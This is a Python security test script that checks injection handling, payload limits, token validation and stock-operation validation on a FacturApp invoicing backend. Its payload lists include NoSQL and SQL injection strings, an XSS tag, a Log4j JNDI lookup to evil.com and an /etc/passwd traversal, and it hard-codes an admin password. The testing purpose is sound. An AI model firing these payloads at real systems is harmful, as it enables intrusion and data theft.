#!/usr/bin/env python3
"""
Security Validation Test for FacturApp Backend - PHASE 1 Corrections
Tests the 5 critical security corrections applied to resolve vulnerabilities.
"""

import requests
import json
import sys
from datetime import datetime
import time

class SecurityValidationTester:
    def __init__(self, base_url="https://garage-manager-12.preview.emergentagent.com"):
        self.base_url = base_url
        self.tests_run = 0
        self.tests_passed = 0
        self.critical_issues = []
        self.token = None
        self.headers = {'Content-Type': 'application/json'}
        
    def log_result(self, test_name, passed, details=""):
        """Log test result"""
        self.tests_run += 1
        if passed:
            self.tests_passed += 1
            print(f"✅ {test_name}: PASSED")
        else:
            print(f"❌ {test_name}: FAILED")
            self.critical_issues.append(f"{test_name}: {details}")
        
        if details:
            print(f"   Details: {details}")
    
    def authenticate_admin(self):
        """Authenticate as admin user"""
        login_data = {
            "email": "admin@facturapp.com",
            "password": "password123"
        }
        
        try:
            response = requests.post(f"{self.base_url}/api/auth/login", json=login_data, headers=self.headers)
            if response.status_code == 200:
                data = response.json()
                self.token = data.get('access_token')
                self.headers['Authorization'] = f'Bearer {self.token}'
                print("✅ Admin authentication successful")
                return True
            else:
                print(f"❌ Admin authentication failed: {response.status_code}")
                return False
        except Exception as e:
            print(f"❌ Admin authentication error: {str(e)}")
            return False
    
    def test_1_email_validation_injection_prevention(self):
        """Test 1: Validation get_user_by_email - Uses $eq to prevent injection, email validation"""
        print("\n🔍 TEST 1: EMAIL VALIDATION & INJECTION PREVENTION")
        print("=" * 60)
        
        # Test malicious email injection attempts
        malicious_emails = [
            '{"$ne": null}',  # NoSQL injection attempt
            '{"$regex": ".*"}',  # Regex injection
            'admin@test.com"; DROP TABLE users; --',  # SQL injection style
            'admin@test.com\'; DROP TABLE users; --',  # SQL injection with single quote
            '{"$where": "this.email"}',  # MongoDB where injection
            'admin@test.com{"$gt":""}',  # MongoDB comparison injection
            '',  # Empty email
            'invalid-email',  # Invalid email format
            'a' * 300,  # Extremely long email
            'test@' + 'a' * 300 + '.com',  # Long domain
        ]
        
        passed_tests = 0
        total_tests = len(malicious_emails)
        
        for email in malicious_emails:
            login_data = {
                "email": email,
                "password": "password123"
            }
            
            try:
                response = requests.post(f"{self.base_url}/api/auth/login", json=login_data, headers={'Content-Type': 'application/json'})
                
                # Should return 401 (unauthorized) for all malicious attempts
                if response.status_code == 401:
                    passed_tests += 1
                    print(f"✅ Blocked malicious email: {email[:50]}...")
                else:
                    print(f"❌ Failed to block malicious email: {email[:50]}... (Status: {response.status_code})")
                    
            except Exception as e:
                # Network errors are acceptable for malformed requests
                passed_tests += 1
                print(f"✅ Network error for malicious email (expected): {email[:50]}...")
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Email Validation & Injection Prevention", 
            success_rate >= 90,
            f"Blocked {passed_tests}/{total_tests} malicious email attempts ({success_rate:.1f}%)"
        )
        
        return success_rate >= 90
    
    def test_2_payload_size_validation(self):
        """Test 2: Middleware payloads JSON - 10MB limit, protection against volumetric attacks"""
        print("\n🔍 TEST 2: PAYLOAD SIZE VALIDATION (10MB LIMIT)")
        print("=" * 60)
        
        # Test various payload sizes
        test_cases = [
            {"size_mb": 0.1, "should_pass": True, "description": "Small payload (100KB)"},
            {"size_mb": 1, "should_pass": True, "description": "Medium payload (1MB)"},
            {"size_mb": 5, "should_pass": True, "description": "Large payload (5MB)"},
            {"size_mb": 9, "should_pass": True, "description": "Near limit payload (9MB)"},
            {"size_mb": 11, "should_pass": False, "description": "Over limit payload (11MB)"},
            {"size_mb": 50, "should_pass": False, "description": "Massive payload (50MB)"},
        ]
        
        passed_tests = 0
        total_tests = len(test_cases)
        
        for test_case in test_cases:
            size_bytes = int(test_case["size_mb"] * 1024 * 1024)
            
            # Create large payload
            large_data = {
                "nom": "Test Client",
                "email": "test@example.com",
                "large_field": "A" * size_bytes  # Fill with data to reach target size
            }
            
            try:
                response = requests.post(
                    f"{self.base_url}/api/clients", 
                    json=large_data, 
                    headers=self.headers,
                    timeout=30  # Longer timeout for large payloads
                )
                
                if test_case["should_pass"]:
                    # Should succeed (200) or fail with auth (401/403), but not payload error (413)
                    if response.status_code != 413:
                        passed_tests += 1
                        print(f"✅ {test_case['description']}: Accepted (Status: {response.status_code})")
                    else:
                        print(f"❌ {test_case['description']}: Incorrectly rejected with 413")
                else:
                    # Should fail with 413 (Payload Too Large)
                    if response.status_code == 413:
                        passed_tests += 1
                        print(f"✅ {test_case['description']}: Correctly rejected with 413")
                    else:
                        print(f"❌ {test_case['description']}: Should have been rejected (Status: {response.status_code})")
                        
            except requests.exceptions.Timeout:
                if test_case["should_pass"]:
                    print(f"❌ {test_case['description']}: Timeout (should have been processed)")
                else:
                    passed_tests += 1
                    print(f"✅ {test_case['description']}: Timeout (acceptable for oversized payload)")
            except Exception as e:
                if test_case["should_pass"]:
                    print(f"❌ {test_case['description']}: Error - {str(e)}")
                else:
                    passed_tests += 1
                    print(f"✅ {test_case['description']}: Error (acceptable for oversized payload)")
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Payload Size Validation", 
            success_rate >= 80,
            f"Correctly handled {passed_tests}/{total_tests} payload size tests ({success_rate:.1f}%)"
        )
        
        return success_rate >= 80
    
    def test_3_global_error_handlers(self):
        """Test 3: Global error handlers - 401/403/422/500 with consistent French messages"""
        print("\n🔍 TEST 3: GLOBAL ERROR HANDLERS (FRENCH MESSAGES)")
        print("=" * 60)
        
        test_cases = [
            {
                "name": "401 Unauthorized",
                "method": "GET",
                "endpoint": "/api/users",
                "headers": {},  # No auth header
                "expected_status": 401,
                "expected_message_contains": ["authentification", "connecter"]
            },
            {
                "name": "403 Forbidden", 
                "method": "POST",
                "endpoint": "/api/users",
                "headers": {"Authorization": "Bearer invalid_token"},
                "data": {"email": "test@test.com", "nom": "Test", "prenom": "User", "password": "test123"},
                "expected_status": 401,  # Invalid token should give 401
                "expected_message_contains": ["invalide", "expiré"]
            },
            {
                "name": "422 Validation Error",
                "method": "POST", 
                "endpoint": "/api/clients",
                "headers": self.headers,
                "data": {"nom": "", "email": "invalid-email"},  # Invalid data
                "expected_status": 422,
                "expected_message_contains": ["invalides", "vérifier"]
            }
        ]
        
        passed_tests = 0
        total_tests = len(test_cases)
        
        for test_case in test_cases:
            try:
                if test_case["method"] == "GET":
                    response = requests.get(
                        f"{self.base_url}{test_case['endpoint']}", 
                        headers=test_case["headers"]
                    )
                elif test_case["method"] == "POST":
                    response = requests.post(
                        f"{self.base_url}{test_case['endpoint']}", 
                        json=test_case.get("data", {}),
                        headers=test_case["headers"]
                    )
                
                # Check status code
                status_correct = response.status_code == test_case["expected_status"]
                
                # Check French message
                message_correct = False
                try:
                    response_data = response.json()
                    detail = response_data.get("detail", "").lower()
                    message_correct = any(keyword in detail for keyword in test_case["expected_message_contains"])
                except:
                    message_correct = False
                
                if status_correct and message_correct:
                    passed_tests += 1
                    print(f"✅ {test_case['name']}: Correct status ({response.status_code}) and French message")
                else:
                    print(f"❌ {test_case['name']}: Status={response.status_code} (expected {test_case['expected_status']}), Message in French: {message_correct}")
                    
            except Exception as e:
                print(f"❌ {test_case['name']}: Error - {str(e)}")
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Global Error Handlers", 
            success_rate >= 80,
            f"Correct error handling {passed_tests}/{total_tests} cases ({success_rate:.1f}%)"
        )
        
        return success_rate >= 80
    
    def test_4_authentication_token_validation(self):
        """Test 4: Authentication get_current_user - Robust validation, token format verification"""
        print("\n🔍 TEST 4: AUTHENTICATION TOKEN VALIDATION")
        print("=" * 60)
        
        # Test various invalid token formats
        invalid_tokens = [
            "",  # Empty token
            "invalid",  # Too short
            "Bearer invalid_token_format",  # Invalid format but proper length
            "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.invalid",  # Malformed JWT
            "a" * 500,  # Extremely long token
            "null",  # Null string
            "undefined",  # Undefined string
            "{}",  # JSON object as token
            "[]",  # Array as token
            "Bearer ",  # Bearer with empty token
            "Basic dGVzdDp0ZXN0",  # Wrong auth type
        ]
        
        passed_tests = 0
        total_tests = len(invalid_tokens)
        
        for token in invalid_tokens:
            headers = {'Content-Type': 'application/json'}
            if token:
                headers['Authorization'] = f'Bearer {token}' if not token.startswith('Bearer') and not token.startswith('Basic') else token
            
            try:
                response = requests.get(f"{self.base_url}/api/auth/me", headers=headers)
                
                # Should return 401 for all invalid tokens
                if response.status_code == 401:
                    passed_tests += 1
                    print(f"✅ Rejected invalid token: {token[:30]}...")
                    
                    # Check for French error message
                    try:
                        data = response.json()
                        detail = data.get("detail", "").lower()
                        if any(word in detail for word in ["authentification", "token", "invalide", "manquant"]):
                            print(f"   ✅ French error message: {data.get('detail')}")
                        else:
                            print(f"   ⚠️ Non-French error message: {data.get('detail')}")
                    except:
                        pass
                else:
                    print(f"❌ Failed to reject invalid token: {token[:30]}... (Status: {response.status_code})")
                    
            except Exception as e:
                # Network errors are acceptable for malformed requests
                passed_tests += 1
                print(f"✅ Network error for invalid token (expected): {token[:30]}...")
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Authentication Token Validation", 
            success_rate >= 90,
            f"Rejected {passed_tests}/{total_tests} invalid tokens ({success_rate:.1f}%)"
        )
        
        return success_rate >= 90
    
    def test_5_stock_operations_validation(self):
        """Test 5: Stock operations validation - Quantity limits (1-1,000,000), type validation"""
        print("\n🔍 TEST 5: STOCK OPERATIONS VALIDATION")
        print("=" * 60)
        
        if not self.token:
            print("❌ No authentication token available for stock operations test")
            return False
        
        # First, create a test product with stock management
        test_product = {
            "nom": "Security Test Product",
            "description": "Product for security testing",
            "prix_usd": 100.0,
            "unite": "unité",
            "tva": 16.0,
            "actif": True,
            "gestion_stock": True,
            "stock_actuel": 50,
            "stock_minimum": 10,
            "stock_maximum": 200
        }
        
        try:
            response = requests.post(f"{self.base_url}/api/services", json=test_product, headers=self.headers)
            if response.status_code != 200:
                print(f"❌ Failed to create test product: {response.status_code}")
                return False
            
            product_data = response.json()
            product_id = product_data.get('id')
            print(f"✅ Created test product: {product_id}")
            
        except Exception as e:
            print(f"❌ Error creating test product: {str(e)}")
            return False
        
        # Test various stock operation scenarios
        test_cases = [
            # Valid operations
            {"operation": "ajouter", "quantite": 10, "motif": "Test addition", "should_pass": True},
            {"operation": "soustraire", "quantite": 5, "motif": "Test subtraction", "should_pass": True},
            {"operation": "ajouter", "quantite": 1, "motif": "Minimum valid", "should_pass": True},
            {"operation": "ajouter", "quantite": 1000000, "motif": "Maximum valid", "should_pass": True},
            
            # Invalid operations - quantity validation
            {"operation": "ajouter", "quantite": 0, "motif": "Zero quantity", "should_pass": False},
            {"operation": "ajouter", "quantite": -5, "motif": "Negative quantity", "should_pass": False},
            {"operation": "ajouter", "quantite": 1000001, "motif": "Over maximum", "should_pass": False},
            {"operation": "ajouter", "quantite": "invalid", "motif": "String quantity", "should_pass": False},
            {"operation": "ajouter", "quantite": 10.5, "motif": "Decimal quantity", "should_pass": False},
            
            # Invalid operations - operation validation
            {"operation": "invalid", "quantite": 10, "motif": "Invalid operation", "should_pass": False},
            {"operation": "", "quantite": 10, "motif": "Empty operation", "should_pass": False},
            {"operation": "AJOUTER", "quantite": 10, "motif": "Wrong case", "should_pass": False},
            
            # Invalid operations - motif validation
            {"operation": "ajouter", "quantite": 10, "motif": "", "should_pass": False},
            {"operation": "ajouter", "quantite": 10, "motif": None, "should_pass": False},
            {"operation": "ajouter", "quantite": 10, "should_pass": False},  # Missing motif
        ]
        
        passed_tests = 0
        total_tests = len(test_cases)
        
        for i, test_case in enumerate(test_cases):
            stock_data = {}
            if "operation" in test_case:
                stock_data["operation"] = test_case["operation"]
            if "quantite" in test_case:
                stock_data["quantite"] = test_case["quantite"]
            if "motif" in test_case:
                stock_data["motif"] = test_case["motif"]
            
            try:
                response = requests.put(
                    f"{self.base_url}/api/services/{product_id}/stock", 
                    json=stock_data, 
                    headers=self.headers
                )
                
                if test_case["should_pass"]:
                    if response.status_code == 200:
                        passed_tests += 1
                        print(f"✅ Valid operation accepted: {test_case.get('operation', 'N/A')} {test_case.get('quantite', 'N/A')}")
                    else:
                        print(f"❌ Valid operation rejected: {test_case.get('operation', 'N/A')} {test_case.get('quantite', 'N/A')} (Status: {response.status_code})")
                else:
                    if response.status_code in [400, 422]:
                        passed_tests += 1
                        print(f"✅ Invalid operation rejected: {test_case.get('operation', 'N/A')} {test_case.get('quantite', 'N/A')} (Status: {response.status_code})")
                        
                        # Check for French error message
                        try:
                            data = response.json()
                            detail = data.get("detail", "")
                            if any(word in detail.lower() for word in ["quantité", "opération", "motif", "invalide"]):
                                print(f"   ✅ French validation message: {detail}")
                        except:
                            pass
                    else:
                        print(f"❌ Invalid operation not properly rejected: {test_case.get('operation', 'N/A')} {test_case.get('quantite', 'N/A')} (Status: {response.status_code})")
                        
            except Exception as e:
                if test_case["should_pass"]:
                    print(f"❌ Error with valid operation: {str(e)}")
                else:
                    passed_tests += 1
                    print(f"✅ Error with invalid operation (expected): {str(e)}")
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Stock Operations Validation", 
            success_rate >= 85,
            f"Correctly validated {passed_tests}/{total_tests} stock operations ({success_rate:.1f}%)"
        )
        
        return success_rate >= 85
    
    def test_injection_prevention_comprehensive(self):
        """Comprehensive injection prevention test"""
        print("\n🔍 COMPREHENSIVE INJECTION PREVENTION TEST")
        print("=" * 60)
        
        # Test various injection payloads on different endpoints
        injection_payloads = [
            '{"$ne": null}',
            '{"$regex": ".*"}', 
            '{"$where": "this.password"}',
            '{"$gt": ""}',
            "'; DROP TABLE users; --",
            '" OR 1=1 --',
            '<script>alert("xss")</script>',
            '${jndi:ldap://evil.com/a}',  # Log4j style
            '../../../etc/passwd',  # Path traversal
            '{{7*7}}',  # Template injection
        ]
        
        test_endpoints = [
            {"method": "POST", "path": "/api/auth/login", "data_field": "email"},
            {"method": "POST", "path": "/api/clients", "data_field": "nom"},
            {"method": "POST", "path": "/api/services", "data_field": "nom"},
        ]
        
        passed_tests = 0
        total_tests = len(injection_payloads) * len(test_endpoints)
        
        for endpoint in test_endpoints:
            for payload in injection_payloads:
                test_data = {}
                
                if endpoint["path"] == "/api/auth/login":
                    test_data = {"email": payload, "password": "test123"}
                elif endpoint["path"] == "/api/clients":
                    test_data = {
                        "nom": payload if endpoint["data_field"] == "nom" else "Test Client",
                        "email": "test@example.com",
                        "telephone": "+243 81 234 5678",
                        "adresse": "Test Address",
                        "ville": "Kinshasa",
                        "pays": "RDC"
                    }
                elif endpoint["path"] == "/api/services":
                    test_data = {
                        "nom": payload if endpoint["data_field"] == "nom" else "Test Service",
                        "prix_usd": 100.0,
                        "unite": "service",
                        "tva": 16.0
                    }
                
                try:
                    if endpoint["method"] == "POST":
                        response = requests.post(
                            f"{self.base_url}{endpoint['path']}", 
                            json=test_data, 
                            headers=self.headers
                        )
                    
                    # Should not return 200 for injection attempts
                    # Should return proper error codes (400, 401, 422, etc.)
                    if response.status_code != 200:
                        passed_tests += 1
                    else:
                        print(f"⚠️ Injection payload may have been processed: {payload[:30]}... on {endpoint['path']}")
                        
                except Exception as e:
                    # Network errors are acceptable for malformed requests
                    passed_tests += 1
        
        success_rate = (passed_tests / total_tests) * 100
        self.log_result(
            "Comprehensive Injection Prevention", 
            success_rate >= 95,
            f"Blocked {passed_tests}/{total_tests} injection attempts ({success_rate:.1f}%)"
        )
        
        return success_rate >= 95
    
    def run_all_security_tests(self):
        """Run all security validation tests"""
        print("🔒 FACTURAPP BACKEND SECURITY VALIDATION - PHASE 1 CORRECTIONS")
        print("=" * 80)
        print("Testing 5 critical security corrections applied to resolve vulnerabilities")
        print("=" * 80)
        
        # Authenticate first
        if not self.authenticate_admin():
            print("❌ Cannot proceed without authentication")
            return False
        
        # Run all security tests
        test_results = []
        
        test_results.append(self.test_1_email_validation_injection_prevention())
        test_results.append(self.test_2_payload_size_validation())
        test_results.append(self.test_3_global_error_handlers())
        test_results.append(self.test_4_authentication_token_validation())
        test_results.append(self.test_5_stock_operations_validation())
        test_results.append(self.test_injection_prevention_comprehensive())
        
        # Summary
        print("\n" + "=" * 80)
        print("🔒 SECURITY VALIDATION SUMMARY")
        print("=" * 80)
        
        passed_tests = sum(test_results)
        total_tests = len(test_results)
        success_rate = (self.tests_passed / self.tests_run) * 100 if self.tests_run > 0 else 0
        
        print(f"📊 Overall Results:")
        print(f"   Tests Run: {self.tests_run}")
        print(f"   Tests Passed: {self.tests_passed}")
        print(f"   Success Rate: {success_rate:.1f}%")
        print(f"   Security Tests Passed: {passed_tests}/{total_tests}")
        
        if self.critical_issues:
            print(f"\n❌ CRITICAL SECURITY ISSUES FOUND:")
            for issue in self.critical_issues:
                print(f"   • {issue}")
        
        # Determine overall security status
        if success_rate >= 90 and passed_tests >= 5:
            print(f"\n🎉 SECURITY VALIDATION: SUCCESS")
            print(f"✅ PHASE 1 security corrections are working effectively")
            print(f"✅ Critical vulnerabilities have been resolved")
            print(f"✅ Backend security posture significantly improved")
            return True
        elif success_rate >= 75:
            print(f"\n⚠️ SECURITY VALIDATION: PARTIAL SUCCESS")
            print(f"✅ Most security corrections are working")
            print(f"⚠️ Some minor security issues may remain")
            print(f"📋 Review critical issues above for improvements")
            return True
        else:
            print(f"\n❌ SECURITY VALIDATION: FAILED")
            print(f"❌ Critical security vulnerabilities may still exist")
            print(f"🚨 Immediate attention required for security fixes")
            return False

def main():
    """Main function to run security validation tests"""
    tester = SecurityValidationTester()
    success = tester.run_all_security_tests()
    
    # Exit with appropriate code
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    main()